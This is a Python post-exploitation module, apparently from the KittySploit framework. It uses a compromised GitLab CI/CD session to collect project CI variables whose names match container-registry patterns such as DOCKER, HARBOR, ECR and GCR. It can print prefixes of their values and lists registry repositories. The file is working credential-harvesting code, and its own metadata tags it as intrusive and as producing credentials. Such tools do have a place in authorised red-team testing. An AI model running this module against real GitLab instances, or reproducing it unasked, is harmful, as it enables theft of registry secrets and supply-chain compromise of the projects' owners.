#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Harvest container registry hints from GitLab CI variables and registry API."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.cicd.cicd_session_mixin import CicdSessionMixin
from lib.protocols.cicd.client import GitlabApiClient


class Module(Post, CicdSessionMixin):
    __info__ = {
        "name": "CI/CD Container Registry Credentials",
        "description": (
            "Collect GitLab CI variables matching registry/docker patterns and "
            "list container registry repositories per project."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.CICD,
        "tags": ["gitlab", "cicd", "registry", "docker"],
        "agent": {
            "risk": "intrusive",
            "approval_required": True,
            "produces": ["credentials"],
        },
    }

    max_projects = OptInteger(20, "Projects to inspect", False)
    include_values = OptBool(False, "Show masked variable value prefixes when API returns them", False)

    REGISTRY_HINTS = ("REGISTRY", "DOCKER", "CR_", "HARBOR", "ACR", "ECR", "GCR")

    def check(self):
        return self.cicd_platform == "gitlab" and self.open_cicd().ping().get("ok")

    def run(self):
        if self.cicd_platform != "gitlab":
            print_error("GitLab session required")
            return False
        client = self.open_cicd()
        api = client if isinstance(client, GitlabApiClient) else client
        list_projects = getattr(api, "list_projects", None)
        project_variables = getattr(api, "project_variables", None)
        if not list_projects or not project_variables:
            print_error("GitLab client incomplete")
            return False

        findings = []
        for project in list_projects(int(self.max_projects or 20)):
            pid = int(project.get("id") or 0)
            name = project.get("path_with_namespace") or project.get("name")
            if not pid:
                continue
            variables = project_variables(pid)
            registry_vars = []
            for var in variables:
                key = str(var.get("key") or "")
                upper = key.upper()
                if any(hint in upper for hint in self.REGISTRY_HINTS):
                    entry = {
                        "key": key,
                        "masked": var.get("masked"),
                        "protected": var.get("protected"),
                    }
                    if self.include_values and var.get("value"):
                        val = str(var.get("value"))
                        entry["value_hint"] = val[:6] + "…" if len(val) > 10 else "…"
                    registry_vars.append(entry)
            repos = api.list_registry_repositories(pid)
            if registry_vars or repos:
                findings.append(
                    {
                        "project": name,
                        "project_id": pid,
                        "variables": registry_vars,
                        "repositories": repos,
                    }
                )
                print_info(
                    f"  {name}: {len(registry_vars)} registry variable(s), "
                    f"{len(repos)} repository listing(s)"
                )

        if not findings:
            print_warning("No registry metadata discovered")
        else:
            print_success(f"Registry surface on {len(findings)} project(s)")

        return self.module_result(success=True, data={"registry_findings": findings})